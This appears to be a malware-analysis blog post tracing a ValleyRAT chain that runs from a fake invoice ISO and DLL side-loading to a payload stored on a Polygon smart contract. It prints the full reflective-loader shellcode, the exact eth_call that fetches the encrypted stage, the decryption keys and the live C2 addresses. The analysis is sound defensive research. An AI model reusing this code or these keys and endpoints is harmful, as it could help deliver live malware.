---
title: "A Purchase Order, a Microsoft-Signed EXE, and a ValleyRAT Payload Factory on Polygon"
excerpt: "A fake invoice, a Microsoft-signed sideload, and a ValleyRAT loader that hides its entire payload inside a Polygon smart contract — reversed down to the shellcode, then mapped to a ~150-build on-chain factory."
date: "2026-12-14"
category: "cybersecurity"
author: "yup.eng"
image: "/blogBanner/brainBanner.png"
---

> **Analyst note up front:** every binary in this post was handled statically and **never executed**. The only "live" interaction with attacker infrastructure was a single **read-only** `eth_call` to public Polygon RPC nodes — no transaction, no cost, no on-chain trace, invisible to the operator. I did not connect to the C2, resolve the domain, or submit anything to a public sandbox. More on that at the end.

## TL;DR

- A malspam **ISO** ("Purchase Order (PO)1214.pdf.iso") drops a **genuinely Microsoft-signed EXE** and a trojanized `VSPMsg.dll`. The signed host is abused as a **DLL side-loading shell**; the DLL runs the malicious code from `DllMain`.
- The DLL is a minimalist **first-stage loader**: three single-byte XOR layers, API-resolution by hash (no `GetProcAddress` in the IAT), and a timing-based anti-analysis gate.
- Its command channel is **EtherHiding**: a JSON-RPC `eth_call` over HTTPS to public Polygon RPC providers, reading a hard-coded smart contract. The contract doesn't return a URL — **it returns the entire next stage** (~189 KB of Salsa20 ciphertext) straight off-chain.
- Decryption chain: **Salsa20/20 → position-independent shellcode stub → reflective PE32+ load → the ValleyRAT core**, which stores its C2 config as an **AES-128-CBC** blob that decodes to a **character-reversed UTF-16** `|key:value|` string. Recovered C2: **`47.84.22.92:443`** (Alibaba Cloud Singapore) + fallback **`https://shougong9.com/hm.txt`**, campaign tag **`默认`** ("default").
- Pulling on the contract's deployer wallet revealed the real story: an **on-chain payload factory** — one bridge-funded wallet that has deployed **1,847 contracts in ~2 months**, including **156 byte-identical ValleyRAT getters (~150 live right now)**, each an individually-keyed build. This is **EtherHiding** — a known, Guardio-named technique — applied in an uncommon, native-PE, China-nexus flavor.

---

## How it starts: a purchase order that isn't

The sample arrives as `Purchase Order (PO)1214.pdf.iso`. The ISO is the point: double-clicking it mounts a drive on Windows, and files served from a mounted image **side-step Mark-of-the-Web**, so the usual "downloaded from the internet" guardrails never fire. Inside sit two files:

| File | Role | SHA-256 |
|---|---|---|
| `Purchase Order (PO)1214.pdf.exe` | Legit Microsoft-signed side-loading host | `a150614db8802e3700db945c42f7e9c2fb03cfdcbea7854b0b072a2e35a11b77` |
| `VSPMsg.dll` | Trojanized proxy loader (the actual malware) | `7cd51f690f29d402277d2d8ae4517738b52cd5809d8e625c16e7713db4fff8f8` |

With "hide known extensions" on (the Windows default), `...pdf.exe` reads as a PDF. The user thinks they're opening an invoice; they're launching a signed Microsoft binary.

That signed binary is the trick. On startup it imports two symbols from `VSPMsg.dll`:

```
VSPMsg.dll : SetErrorMessageModule, GetErrorMessageModule
```

Because Windows resolves a DLL from the application's own directory first, the attacker's `VSPMsg.dll` — sitting right next to the EXE — wins. It exports exactly those two symbols as thin stubs, so the loader is satisfied and the host runs "normally." The malicious logic doesn't even wait to be called: it executes from **`DllMain` on `DLL_PROCESS_ATTACH`**. The DLL even keeps XOR-obfuscated machinery to forward the two real exports to the genuine `VSPMsg.dll`, so the host app keeps working and nothing looks broken.

A word on the signatures, because it's easy to overclaim: the **host EXE is legitimately Microsoft-signed** (that's what buys the chain its initial trust). The **DLL carries the same `CN=Microsoft Corporation` Authenticode identity**, but its code section was tampered with, so that signature **cannot validate** against the modified file — a lifted cert, not a real one. (I didn't run `signtool` — no Windows host in the lab — so treat that last point as inferred from the patched `.text`.)

## The loader that imports almost nothing

`VSPMsg.dll` is a PE32+ DLL whose import table is conspicuously bare: some `KERNEL32` heap/loader/timing calls and two `USER32` functions (`GetDC`/`ReleaseDC`). **No `GetProcAddress`. No WinHTTP, no sockets, no `VirtualAlloc`/`CreateThread`.** Everything interesting is resolved at runtime, which is the whole design.

**Three XOR layers.** Config strings are decrypted byte-by-byte onto the stack, each inside the function that uses it, so plaintext never lingers:

| Key | Protects |
|---|---|
| `0x17` | Network/RPC config — `winhttp.dll`, the JSON-RPC template, the three Polygon hosts, `POST`, headers, the `"result":"0x` marker, the hex alphabet |
| `0x93` | Module names loaded at runtime — `kernel32.dll`, `ntdll.dll`, `user32.dll` |
| `0xd8` | The **Polygon contract address** and the **`eth_call` selector** |

**API hashing.** A `GetProcAddress`-by-hash routine walks a module's export directory and returns the function whose name hashes to a constant, keeping WinHTTP, allocation, and thread-creation APIs off any naive IAT/string scan.

**An anti-analysis gate.** Before any network activity, the DLL resolves timing APIs by hash and compares elapsed ticks against `0x493e0` (300,000) and `0x1b7740` (1,800,000). If the environment looks instrumented or stepped, `DllMain` simply returns and **aborts before touching C2**. Only if the coast is clear does it spin up a worker thread (via an ntdll `NtCreateThreadEx`-shaped primitive) that runs the resolver.

## The blockchain is the dropper: EtherHiding on Polygon

Here's the interesting part. The decrypted (XOR `0x17`) network config reassembles into a JSON-RPC template and a fallback list of **legitimate public Polygon RPC providers**:

| # | Host | Path |
|---|---|---|
| 1 | `polygon-bor-rpc.publicnode.com` | `/` |
| 2 | `polygon.gateway.tenderly.co` | `/` |
| 3 | `polygon.api.onfinality.io` | `/public` |

They're tried in order, over **HTTPS/443**, with `User-Agent: Mozilla/5.0`. The contract address and selector come out of the XOR `0xd8` layer:

- **`to`:** `0x735e439b0C4FF005D42a856897Ca7a87a8d5827F`
- **`data`:** `0x2cae8ae4` — a 4-byte, no-argument getter selector

So the request a defender would see on the wire is just this:

```http
POST / HTTP/1.1
Host: polygon-bor-rpc.publicnode.com
User-Agent: Mozilla/5.0
Content-Type: application/json

{"jsonrpc":"2.0","method":"eth_call","params":[{"to":"0x735e439b0C4FF005D42a856897Ca7a87a8d5827F","data":"0x2cae8ae4"},"latest"],"id":1}
```

This is **EtherHiding** — storing attacker-controlled data in a smart contract and reading it at runtime with a free, anonymous `eth_call`. It's attractive because the contract can't be taken down like a domain, the lookup blends into ordinary Web3 traffic, and the operator can repoint victims with one cheap transaction.

The twist in *this* sample: most EtherHiding stores a tiny string (a C2 domain). This getter returns a Solidity `bytes` value whose length word declares **193,745 bytes** — the **entire encrypted next stage lives on-chain**, not a pointer to it. One read gives you the whole implant:

```
result = 0x
  0000…0020                     ← ABI offset (32)
  …00000002f4d1                 ← length = 0x2f4d1 = 193,745 bytes
  0111d33bfc97173b…             ← 193,745 bytes of ciphertext (entropy 7.999)
```

There's a wrinkle, though. I sent the loader's exact `eth_call` to all three of its hard-coded providers, and every one rejected it:

```
call returned result of length 193824 exceeding limit 100000
```

`publicnode`, `tenderly`, and `onfinality` each **cap an `eth_call` response at 100,000 bytes**; the ABI-framed payload is ~193,824 bytes (the 193,745-byte `bytes` value plus the offset/length words and padding). It only came back from `polygon.drpc.org`, which has no cap.

### Does this build even work?

So, to be fair about it: **as configured and tested today (2026-12-14), this sample would fail to pull its payload.** The stage-1 loader knows *only* the Polygon contract — it has no HTTP fallback (the `shougong9.com` URL lives in stage-3, which never runs if stage-1 can't fetch stage-2). It makes a single no-argument `eth_call` for the whole blob, walks its three providers in order, and today all three return a JSON error with no `"result":"0x…"` to decode. The chain dies at the fetch.

That doesn't mean the *campaign* is broken, and I want to be honest about what I can't see from one sample:

- The **payload is live and retrievable** from an uncapped node, so the contract works fine for any loader pointed at a provider without the cap.
- We only know **this build's** three endpoints. The 156 getters are individually keyed; other victims' loaders plausibly carry different (uncapped) RPC lists.
- The payload may have been **smaller when these endpoints were chosen**, or the providers may have **tightened their caps** afterward — 194 KB behind a 100 KB ceiling reads like drift, not design.
- And at ~150 drops a day, shipping one victim-batch an over-sized payload its own endpoints can't return is exactly the kind of mistake a **factory** makes.

Net: this specific dropper looks **stale or broken as of analysis**, while the wider operation stays functional through uncapped RPC nodes. It's worth stating plainly — a 194 KB blob behind a 100 KB cap is the first thing a careful reader will notice, and it's a more interesting detail than a tidy "it just works."

## Peeling the payload: Salsa20 → shellcode → reflective PE → ValleyRAT

The on-chain blob is **Salsa20/20**, and the deobfuscation is entirely in the DLL — no guessing required. The decryptor uses the `expand 32-byte k` sigma constants, 10 double-rounds, and a 64-bit block counter. Key and nonce are hard-coded:

```
Salsa20 key   : c17f5c16b25232c368fedd79ab5e433c3a39dae4a0843e626b2ea44a246e6ab5
Salsa20 nonce : 8144bac9bc2b80a8   (counter starts at 0)
```

I rebuilt Salsa20 in a few lines of Python and sanity-checked it against the spec's own vector — `quarterround(1,0,0,0) = (0x08008145, 0x80, 0x10200, 0x20500000)` — before pointing it at the blob. Decryption drops the entropy from 7.999 to 6.028 and yields valid x64 code — a position-independent **loader stub** that begins with `jmp +0x443` over its helper routines. The stub carries an embedded **PE32+ at offset `0x6d1`**:

```
193,745 (on-chain blob)  =  1,745 (shellcode loader)  +  192,000 (embedded PE)
```

(For the record: this corrected an early wrong assumption of mine — that the blob would decrypt straight to an `MZ`. The DLL only proves "a PE gets reflectively mapped," not "the plaintext *is* a PE at offset 0." The PE is carried *inside* the shellcode.)

### The loader stub, in bytes

The stub is tiny — 1,745 bytes, `sha256 f1b56e55ce2c68af04c839d86a7c7fb8cc6553decab361535b2cf9e5fa0c7872` — and self-contained (no CRT, no imports of its own). Its first bytes are the jump over the helper routines, a standard x64 prologue, and the start of an export-directory parser:

```
0000  e9 43 04 00 00 90 90 90 48 8b c4 48 89 58 08 48   .C......H..H.X.H
0010  89 68 10 48 89 70 18 48 89 78 20 41 56 48 83 ec   .h.H.p.H.x AVH..
0020  20 48 63 41 3c 4c 8b c9 49 8b d8 8b 8c 08 88 00    HcA<L..I.......
0030  00 00 8b ea 85 c9 74 6a 42 83 bc 08 8c 00 00 00   ......tjB.......
```

That helper (at `0x08`) is a `GetProcAddress`-by-hash routine: it parses a module's export directory and hashes each exported name with a rolling `h = h*0xB1 + c`, clears bit 31, and compares to a target constant.

```asm
0021  48 63 41 3c        movsxd rax, [rcx+0x3c]      ; e_lfanew
002b  8b 8c 08 88 00 00  mov   ecx, [rax+rcx+0x88]   ; Export Directory RVA
0050  44 8b 40 20        mov   r8d, [rax+0x20]       ; AddressOfNames
007a  69 c9 b1 00 00 00  imul  ecx, ecx, 0xB1        ; h = h*0xB1
0083  03 c8              add   ecx, eax              ;      + char
008f  0f ba f1 1f        btr   ecx, 0x1f             ; clear bit 31
0093  3b cd              cmp   ecx, ebp              ; == target hash?
```

The loader body then walks the PEB to find `kernel32.dll` by that same hash before resolving `VirtualAlloc`/`VirtualProtect`/`LoadLibraryA` and mapping the embedded PE:

```asm
0465  65 48 8b 00        mov   rax, gs:[rax]         ; PEB (gs:[0x60])
046a  48 8b 48 18        mov   rcx, [rax+0x18]       ; PEB->Ldr
046e  48 8b 51 20        mov   rdx, [rcx+0x20]       ; InLoadOrderModuleList
049f  69 c9 b1 00 00 00  imul  ecx, ecx, 0xB1        ; same x0xB1 hash
04b3  81 f9 20 17 d2 13  cmp   ecx, 0x13d21720       ; == kernel32.dll
```

This is the evidence that the on-chain blob isn't inert data — it's an executable, position-independent reflective loader that carries the ValleyRAT PE at offset `0x6d1`.

I'll be honest: reversing this stub by hand was the first time in a while I had to reach back for my OSED. EXP-301 drills exactly this material — PEB walks, API hashing, hand-rolled reflective loaders, relocation fix-ups — and I was running on a *vague* memory of it, re-deriving the `gs:[0x60]` → `Ldr` → `InLoadOrderModuleList` offsets from a half-remembered diagram rather than muscle memory. It came back quickly enough once that `imul …, 0xB1` showed up a second time: same hash routine, two call sites, so resolve it once and the rest of the loader falls open.

If you want to follow along at the byte level, here's the whole thing:

<details><summary>Full 1,745-byte shellcode hex dump (click to expand)</summary>
<pre><code>0000  e9 43 04 00 00 90 90 90 48 8b c4 48 89 58 08 48  .C......H..H.X.H
0010  89 68 10 48 89 70 18 48 89 78 20 41 56 48 83 ec  .h.H.p.H.x AVH..
0020  20 48 63 41 3c 4c 8b c9 49 8b d8 8b 8c 08 88 00   HcA&lt;L..I.......
0030  00 00 8b ea 85 c9 74 6a 42 83 bc 08 8c 00 00 00  ......tjB.......
0040  00 74 5f 49 8d 04 09 44 8b 58 18 45 85 db 74 52  .t_I...D.X.E..tR
0050  44 8b 40 20 8b 78 1c 8b 70 24 4d 03 c1 49 03 f9  D.@ .x..p$M..I..
0060  49 03 f1 33 d2 45 85 db 74 38 45 8b 10 4d 03 d1  I..3.E..t8E..M..
0070  33 c9 41 8a 02 4d 8b f2 eb 11 69 c9 b1 00 00 00  3.A..M....i.....
0080  0f be c0 03 c8 49 ff c6 41 8a 06 84 c0 75 eb 0f  .....I..A....u..
0090  ba f1 1f 3b cd 74 28 ff c2 49 83 c0 04 41 3b d3  ...;.t(..I...A;.
00a0  72 c8 33 c0 48 8b 5c 24 30 48 8b 6c 24 38 48 8b  r.3.H.\$0H.l$8H.
00b0  74 24 40 48 8b 7c 24 48 48 83 c4 20 41 5e c3 48  t$@H.|$HH.. A^.H
00c0  85 db 75 0c 0f b7 0c 56 8b 04 8f 49 03 c1 eb d4  ..u....V...I....
00d0  49 8b d2 49 8b c9 ff d3 eb ca cc cc 48 8b c4 48  I..I........H..H
00e0  89 58 08 48 89 68 10 48 89 70 18 4c 89 48 20 57  .X.H.h.H.p.L.H W
00f0  41 54 41 55 41 56 41 57 48 83 ec 20 b8 4d 5a 00  ATAUAVAWH.. .MZ.
0100  00 4d 8b f9 4d 8b e0 48 8b f2 4c 8b e9 66 39 02  .M..M..H..L..f9.
0110  0f 85 fa 02 00 00 48 63 7a 3c 48 03 fa 81 3f 50  ......Hcz&lt;H...?P
0120  45 00 00 0f 85 e7 02 00 00 b8 64 86 00 00 66 39  E.........d...f9
0130  47 04 0f 85 d8 02 00 00 b8 0b 02 00 00 66 39 47  G............f9G
0140  18 0f 85 c9 02 00 00 8b 57 50 33 c9 41 b8 00 30  ........WP3.A..0
0150  00 00 44 8d 49 40 41 ff 55 10 48 8b d8 33 c0 48  ..D.I@A.U.H..3.H
0160  85 db 0f 84 aa 02 00 00 44 8b 47 54 48 8b d6 48  ........D.GTH..H
0170  8b cb 41 ff 55 30 48 63 7b 3c 45 33 db 48 03 fb  ..A.U0Hc{&lt;E3.H..
0180  41 8b eb 66 44 3b 5f 06 73 47 4c 8d b7 18 01 00  A..fD;_.sGL.....
0190  00 45 39 5e fc 74 2c 41 8b 4e fc 48 03 cb 45 39  .E9^.t,A.N.H..E9
01a0  1e 74 10 41 8b 56 04 45 8b 06 48 03 d6 41 ff 55  .t.A.V.E..H..A.U
01b0  30 eb 0d 44 39 5f 38 76 0a 8b 57 38 41 ff 55 28  0..D9_8v..W8A.U(
01c0  45 33 db 0f b7 47 06 ff c5 49 83 c6 28 3b e8 7c  E3...G...I..(;.|
01d0  c0 8b 87 b0 00 00 00 85 c0 0f 84 b2 00 00 00 44  ...............D
01e0  39 9f b4 00 00 00 0f 84 a5 00 00 00 48 8d 14 03  9...........H...
01f0  44 8b 4a 04 8b 0a 41 03 c9 0f 84 92 00 00 00 be  D.J...A.........
0200  00 f0 00 00 bd ff 0f 00 00 41 8b c1 4d 8b c3 48  .........A..M..H
0210  83 e8 08 48 d1 e8 4c 63 d0 85 c0 7e 5f 46 0f b7  ...H..Lc...~_F..
0220  4c 42 08 b9 00 30 00 00 41 0f b7 c1 66 23 c6 66  LB...0..A...f#.f
0230  3b c1 75 13 8b 0a 4c 23 cd 4a 8d 04 0b 48 03 c8  ;.u...L#.J...H..
0240  8b c3 2b 47 30 01 01 46 0f b7 4c 42 08 b9 00 a0  ..+G0..F..LB....
0250  00 00 41 0f b7 c1 66 23 c6 66 3b c1 75 16 8b 0a  ..A...f#.f;.u...
0260  4c 23 cd 4a 8d 04 0b 48 03 c8 48 8b c3 48 2b 47  L#.J...H..H..H+G
0270  30 48 01 01 49 ff c0 4d 3b c2 7c a1 8b 42 04 48  0H..I..M;.|..B.H
0280  03 d0 44 8b 4a 04 8b 0a 41 03 c9 0f 85 78 ff ff  ..D.J...A....x..
0290  ff 8b 87 90 00 00 00 85 c0 0f 84 90 00 00 00 44  ...............D
02a0  39 9f 94 00 00 00 0f 84 83 00 00 00 48 8d 34 03  9...........H.4.
02b0  8b 46 0c 85 c0 74 78 8b c8 48 03 cb 41 ff 55 08  .F...tx..H..A.U.
02c0  45 33 db 48 8b e8 48 85 c0 0f 84 31 01 00 00 8b  E3.H..H....1....
02d0  0e 85 c9 75 03 8b 4e 10 44 8b 7e 10 44 8b f1 4c  ...u..N.D.~.D..L
02e0  03 f3 4c 03 fb eb 30 48 b9 00 00 00 00 00 00 00  ..L...0H........
02f0  80 48 85 c1 74 05 0f b7 d0 eb 07 48 8d 53 02 48  .H..t......H.S.H
0300  03 d0 48 8b cd 41 ff 55 00 49 83 c6 08 49 89 07  ..H..A.U.I...I..
0310  49 83 c7 08 45 33 db 49 8b 06 48 85 c0 75 c8 8b  I...E3.I..H..u..
0320  46 20 48 83 c6 14 85 c0 75 8d 4c 8b 7c 24 68 8b  F H.....u.L.|$h.
0330  87 d0 00 00 00 85 c0 74 39 48 8b 6c 18 18 be 07  .......t9H.l....
0340  00 00 00 4d 8b f3 48 2b f5 48 c1 ee 03 48 85 ed  ...M..H+.H...H..
0350  49 0f 45 f3 48 85 f6 74 19 45 33 c0 48 8b cb 41  I.E.H..t.E3.H..A
0360  8d 50 01 ff 55 00 49 ff c6 48 8d 6d 08 4c 3b f6  .P..U.I..H.m.L;.
0370  75 e7 8b 47 28 48 03 c3 74 0d 4d 8b c4 ba 01 00  u..G(H..t.M.....
0380  00 00 48 8b cb ff d0 33 c0 4d 85 ff 0f 84 ae 00  ..H....3.M......
0390  00 00 4c 8b 74 24 70 4d 85 f6 0f 84 a0 00 00 00  ..L.t$pM........
03a0  8b 8f 88 00 00 00 49 89 06 85 c9 0f 84 8f 00 00  ......I.........
03b0  00 39 87 8c 00 00 00 0f 84 83 00 00 00 48 8d 3c  .9...........H.&lt;
03c0  0b 39 47 18 74 7a 44 8b 67 20 8b 6f 1c 44 8b 7f  .9G.tzD.g .o.D..
03d0  24 4c 03 e3 48 03 eb 4c 03 fb 8b f0 39 47 14 76  $L..H..L....9G.v
03e0  5f 48 8b 54 24 68 8b c6 41 8b 0c 84 48 03 cb 41  _H.T$h..A...H..A
03f0  ff 55 20 85 c0 74 38 ff c6 3b 77 14 72 e3 eb 40  .U ..t8..;w.r..@
0400  8b 57 50 41 b8 00 40 00 00 48 8b cb 41 ff 55 18  .WPA..@..H..A.U.
0410  33 c0 48 8b 5c 24 50 48 8b 6c 24 58 48 8b 74 24  3.H.\$PH.l$XH.t$
0420  60 48 83 c4 20 41 5f 41 5e 41 5d 41 5c 5f c3 8b  `H.. A_A^A]A\_..
0430  c6 41 0f b7 0c 47 8b 44 8d 00 48 03 c3 49 89 06  .A...G.D..H..I..
0440  b8 01 00 00 00 eb cb cc 48 89 5c 24 18 48 89 74  ........H.\$.H.t
0450  24 20 55 57 41 54 41 56 41 57 48 8b ec 48 83 ec  $ UWATAVAWH..H..
0460  70 33 c0 04 60 65 48 8b 00 90 48 8b 48 18 48 8b  p3..`eH...H.H.H.
0470  51 20 eb 4e 0f b7 42 48 4c 8b 42 50 33 c9 d1 e8  Q .N..BHL.BP3...
0480  85 c0 7e 2b 44 8b c8 41 0f b7 00 4d 8d 40 02 66  ..~+D..A...M.@.f
0490  83 f8 61 72 0a 41 ba e0 ff 00 00 66 41 03 c2 69  ..ar.A.....fA..i
04a0  c9 b1 00 00 00 0f b7 c0 03 c8 49 ff c9 75 d8 0f  ..........I..u..
04b0  ba f1 1f 81 f9 20 17 d2 13 0f 84 f9 00 00 00 48  ..... .........H
04c0  8b 12 48 85 d2 75 ad 33 f6 45 33 c0 ba ca 95 64  ..H..u.3.E3....d
04d0  19 48 8b ce e8 2f fb ff ff ba e6 d8 14 52 48 8b  .H.../.......RH.
04e0  ce 4c 8b c0 48 8b f8 48 89 45 c0 e8 18 fb ff ff  .L..H..H.E......
04f0  4c 8b c7 ba 32 ee 9d 29 48 8b ce 48 8b d8 48 89  L...2..)H..H..H.
0500  45 c8 e8 01 fb ff ff 4c 8b c7 ba 39 61 b6 72 48  E......L...9a.rH
0510  8b ce 4c 8b f0 48 89 45 d0 e8 ea fa ff ff 4c 8b  ..L..H.E......L.
0520  c7 ba bf 20 b3 04 48 8b ce 4c 8b f8 48 89 45 d8  ... ..H..L..H.E.
0530  e8 d3 fa ff ff 48 8d 4d 30 c7 45 30 6e 74 64 6c  .....H.M0.E0ntdl
0540  48 89 45 e0 66 c7 45 34 6c 00 ff d3 4c 8b c7 ba  H.E.f.E4l...L...
0550  ab 03 cc 74 48 8b c8 48 8b d8 e8 a9 fa ff ff 4c  ...tH..H.......L
0560  8b c7 ba 32 c6 e0 6d 48 8b cb 48 89 45 e8 e8 95  ...2..mH..H.E...
0570  fa ff ff 48 83 65 38 00 48 8d 1d dd 00 00 00 8b  ...H.e8.H.......
0580  7b 0d 33 f6 48 89 45 f0 48 03 fb 39 73 01 74 53  {.3.H.E.H..9s.tS
0590  44 8b 63 01 8b 53 05 44 8d 4e 04 33 c9 41 b8 00  D.c..S.D.N.3.A..
05a0  10 00 00 4c 03 e3 41 ff d6 4c 8b f0 48 85 c0 75  ...L..A..L..H..u
05b0  10 33 c0 e9 8b 00 00 00 48 8b 72 20 e9 08 ff ff  .3......H.r ....
05c0  ff 44 8b 4b 05 8b 53 09 4c 8b c0 48 8b cf 41 ff  .D.K..S.L..H..A.
05d0  d4 83 f8 ff 74 20 3b 43 05 75 1b 49 8b fe be 01  ....t ;C.u.I....
05e0  00 00 00 80 3b 00 75 1f 48 85 ff 74 3f 4c 8d 43  ....;.u.H..t?L.C
05f0  11 45 33 c9 eb 1d 8b 53 05 41 b8 00 40 00 00 49  .E3....S.A..@..I
0600  8b ce 41 ff d7 eb aa 48 85 ff 74 20 4c 8d 4b 11  ..A....H..t L.K.
0610  45 33 c0 48 8d 45 38 48 8d 4d c0 48 8b d7 48 89  E3.H.E8H.M.H..H.
0620  44 24 20 e8 b4 fa ff ff 4c 8b 7d d8 85 f6 74 0f  D$ .....L.}...t.
0630  8b 53 05 41 b8 00 40 00 00 48 8b cf 41 ff d7 48  .S.A..@..H..A..H
0640  8b 45 38 ff d0 4d 8b dc 49 8b 5b 40 49 8b 73 48  .E8..M..I.[@I.sH
0650  49 8b e3 41 5f 41 5e 41 5c 5f 5d c3 00 00 00 00  I..A_A^A\_].....
0660  00 00 ee 02 00 00 ee 02 00 75 00 00 00 30 00 00  .........u...0..
0670  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00  ................
0680  00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00  ................
...   (zero padding to 0x6d1, where the embedded PE begins)</code></pre></details>

From there the stub validates and maps the embedded image — `MZ` / `PE\0\0` / machine `0x8664` / optional-header magic `0x20B`, allocate `SizeOfImage`, copy sections, apply `DIR64`/`HIGHLOW` relocations, resolve imports, and call the entry as `DllMain(…, DLL_PROCESS_ATTACH, …)`. Nothing ever hits disk.

The mapped image is the **ValleyRAT core**: a 192,000-byte native PE32+, compiled **2026-11-19**. It barely bothers to hide — its import table reads like a capability sheet:

| Import group | Capability |
|---|---|
| `WS2_32` (`WSASocket`, `connect`, `send`/`recv`, `WSACreateEvent`) | raw-socket C2 channel |
| `WINHTTP` (`WinHttpOpen`/`Connect`/`OpenRequest`/`SendRequest`/`ReadData`) | HTTP(S) C2 channel |
| `bcrypt` + `Secur32` (`BCryptEncrypt`/`Decrypt`, `GenerateSymmetricKey`, `HashData`, `GenRandom`) | encrypted comms / config (CNG) |
| `VirtualAllocEx`, `OpenProcess`, `CreateProcessA`, `Get`/`SetThreadContext`, `ResumeThread` | process hollowing / thread hijack |
| string `Windows\System32\tracerpt.exe` | signed-LOLBin injection target |
| `ADVAPI32` `Reg*` | registry persistence / config |

## The C2, hidden twice

ValleyRAT doesn't keep its C2 in clear text. The config is an **AES-128-CBC** blob in `.data` (magic `0xf14ec0ec`), decrypted via Windows CNG (`BCryptImportKey` → `BCryptDecrypt`) with a key hard-coded in `.rdata` — stored as two **byte-reversed** qwords, which cost me a pass until I noticed the halves were swapped:

```
AES-128 key : c37f14a8529de13b6af825d40eb74891
```

The plaintext is UTF-16LE **and stored character-reversed**. You can watch the trick in the raw bytes: the update URL sits in the decrypted config as `txt.mh/moc.9gnoguohs//:sptth`, which only becomes `https://shougong9.com/hm.txt` once you read every character backwards. Un-reverse the whole thing and the configuration falls out as `|key:value|` pairs:

```
|p1:47.84.22.92|o1:443|t1:1|p2:|o2:|t2:1|p3:|o3:|t3:1|dd:1|cl:1|fz:默认|bb:1.0|bz:ws
|jp:1|bh:0|ll:0|dl:1|sh:0|kl:0|bd:0|ur:https://shougong9.com/hm.txt
|ps:3f7ac1852d9e46b071f308ad5ce92467b81a934fd2607ec538a9158b4cd702f6|
```

| Field | Value | Meaning |
|---|---|---|
| `p1`/`o1`/`t1` | `47.84.22.92` / `443` / `1` | Primary C2 host / port / type (`1` = TCP) |
| `ur` | `https://shougong9.com/hm.txt` | HTTP update/fallback channel |
| `fz` | `默认` ("default") | campaign/group name — Chinese, a classic ValleyRAT/Winos tell |
| `ps` | `3f7ac1…02f6` | bot/campaign signature ID |
| `bb` / `bz` | `1.0` / `ws` | build version / transport tag |

The `t1:1` TCP flag and the marker-tagged config format line up exactly with public ValleyRAT documentation (e.g. [Zscaler's variant analysis](https://www.zscaler.com/blogs/security-research/technical-analysis-latest-variant-valleyrat)), which is a nice independent confirmation of the family.

## Following the money and the metadata

With a C2 and a contract in hand, I did a round of **strictly passive** recon — registries, third-party datasets, and anonymous chain reads only.

- **C2 `47.84.22.92:443`** → AS45102, **Alibaba Cloud, Singapore** datacenter (hosting; no reverse DNS). China-nexus actors routinely use Alibaba's overseas regions.
- **`shougong9.com`** → registrar **GMO/Onamae.com** (JP), created **2026-07-22**, nameservers `a2.share-dns.com` / `b2.share-dns.net` (Chinese DNS). The fallback domain was pre-staged ~5 months before the payload drop.
- **The contract** `0x735e…827F` → a 2,069-byte unverified Solidity contract, 0 POL balance, created **2026-12-01** for about **$0.01** in gas. Polygonscan notes **157 contracts share its exact bytecode** — a reused kit.
- **The deployer** `0x15c9a9dB55d772D992A98eC1D7ac89659c01763D` → funded on **2026-10-14 via the Relay Router V3 bridge** (bridge funding conveniently severs the exchange→wallet trail), **1,913 transactions**, last active the same day I analyzed it, and its most recent 25 transactions were **all contract creations**.

That last detail is what turned a single-sample writeup into a campaign one.

## Mapping the factory

An EOA's contract addresses are deterministic — `keccak256(rlp([deployer, nonce]))[12:]`. So I didn't need any paid "list transactions" API: I derived every address this wallet could have created and confirmed each with a read-only `eth_getCode`. (I implemented Keccak-256 from scratch — Python's `hashlib.sha3_256` is NIST SHA-3, not Ethereum's Keccak — and self-tested it against the known contract at nonce 1443 before trusting a single result.)

**1,847 live contracts.** Bucketed by bytecode length, the wallet's purpose is obvious — it's a **generic on-chain data host using the SSTORE2 pattern** (payload bytes stored *as* contract code, ~24 KB per chunk, just under the EVM limit) with periodic "getter" contracts that stitch chunks into one `eth_call`:

| Kit (code size) | Count | Role |
|---|---:|---|
| 24,001 B | 1,392 | SSTORE2 data chunks (the raw payload bytes) |
| **2,069 B** | **156** | **ValleyRAT getters — all byte-identical** (= Polygonscan's "157") |
| 1,746 B | 114 | a *second* getter family (each unique → different campaign) |
| 2,462 / 18,578 / 21,650 / 1,141 B … | 179 | other kits / blobs |

So the wallet is a **multi-tenant payload factory**, and our ValleyRAT run is the block of **156 identical 2,069-byte getters**. I measured every one of them read-only:

- **150 live, 6 retired** (zeroed slots).
- Payload sizes cluster tightly: **193,745 B ×114** (identical to our build), 189,649 ×26, 186,577 ×9, 192,000 ×1.
- The getters span deployer nonces ~354→1,900 — roughly **late-October through mid-December 2026, ~30 deploys a day, still active.**

Then the limit of chain-only analysis showed itself, and it's a nice piece of tradecraft: decrypting each getter's payload with **our** build's Salsa20 key worked for **our contract only**. Every other build Salsa20-decrypts to noise. The getters are byte-identical and the payloads are the same size class — same kit — but **each build ships its own Salsa20 key inside its own dropped DLL**. We can prove the scale and the family, but we can't read the other ~149 builds' C2s without each victim's loader. From the chain alone, cross-victim pivoting is deliberately blocked.

The picture, then, is not "a dropper." It's an **industrial EtherHiding staging operation**: one bridge-funded Polygon wallet mass-producing per-victim, individually-keyed ValleyRAT payloads (≈150 live as I write this), behind a reusable getter/SSTORE2 kit, with at least one other malware family riding the same wallet. Taking down any single contract is meaningless — the operator redeploys for a cent.

## Is blockchain delivery new? No — but this flavor is uncommon

Short answer: **this is EtherHiding, a known and actively tracked technique — not a new one.** It was named and first documented by **Guardio Labs in October 2023** ([writeup](https://medium.com/@guardiosecurity/etherhiding-hiding-web2-malicious-code-in-web3-smart-contracts-65ea78efad16)), originally on BNB Smart Chain behind the ClearFake fake-update web campaigns. It maps cleanly to **MITRE ATT&CK T1102.001 (Dead Drop Resolver)** plus `T1105`. Google's GTIG later tied North Korean activity to it, and through 2025–2026 it migrated onto **Polygon** specifically (GuidePoint tracked a Polygon C2 campaign from Nov 2025; it also shows up in macOS ClickFix kits and the "Aeternum" botnet).

What's genuinely uncommon here — and worth the writeup — is the *implementation*:

1. **A native Windows PE, China-nexus, does the `eth_call` itself.** Nearly all public EtherHiding is browser/JavaScript web-inject. A compiled ValleyRAT loader resolving its stage off-chain is rare, and I could find **no public reporting** tying ValleyRAT to EtherHiding — searches for this domain, IP, and contract returned nothing.
2. **The whole payload lives on-chain,** not just a C2 string — the blockchain is the payload CDN. It's so large, in fact, that it exceeds the **100 KB `eth_call` response cap** enforced by the very RPC endpoints the malware hard-codes: call those providers today and they return an error instead of the payload (I read it from an uncapped node).
3. **It's bolted onto mature commodity tradecraft** — signed-binary sideloading, multi-XOR + API hashing, Salsa20, reflective loading, AES-config RAT. That blend of old-school sideload + Web3 dead-drop + per-build keying is the distinctive signature.

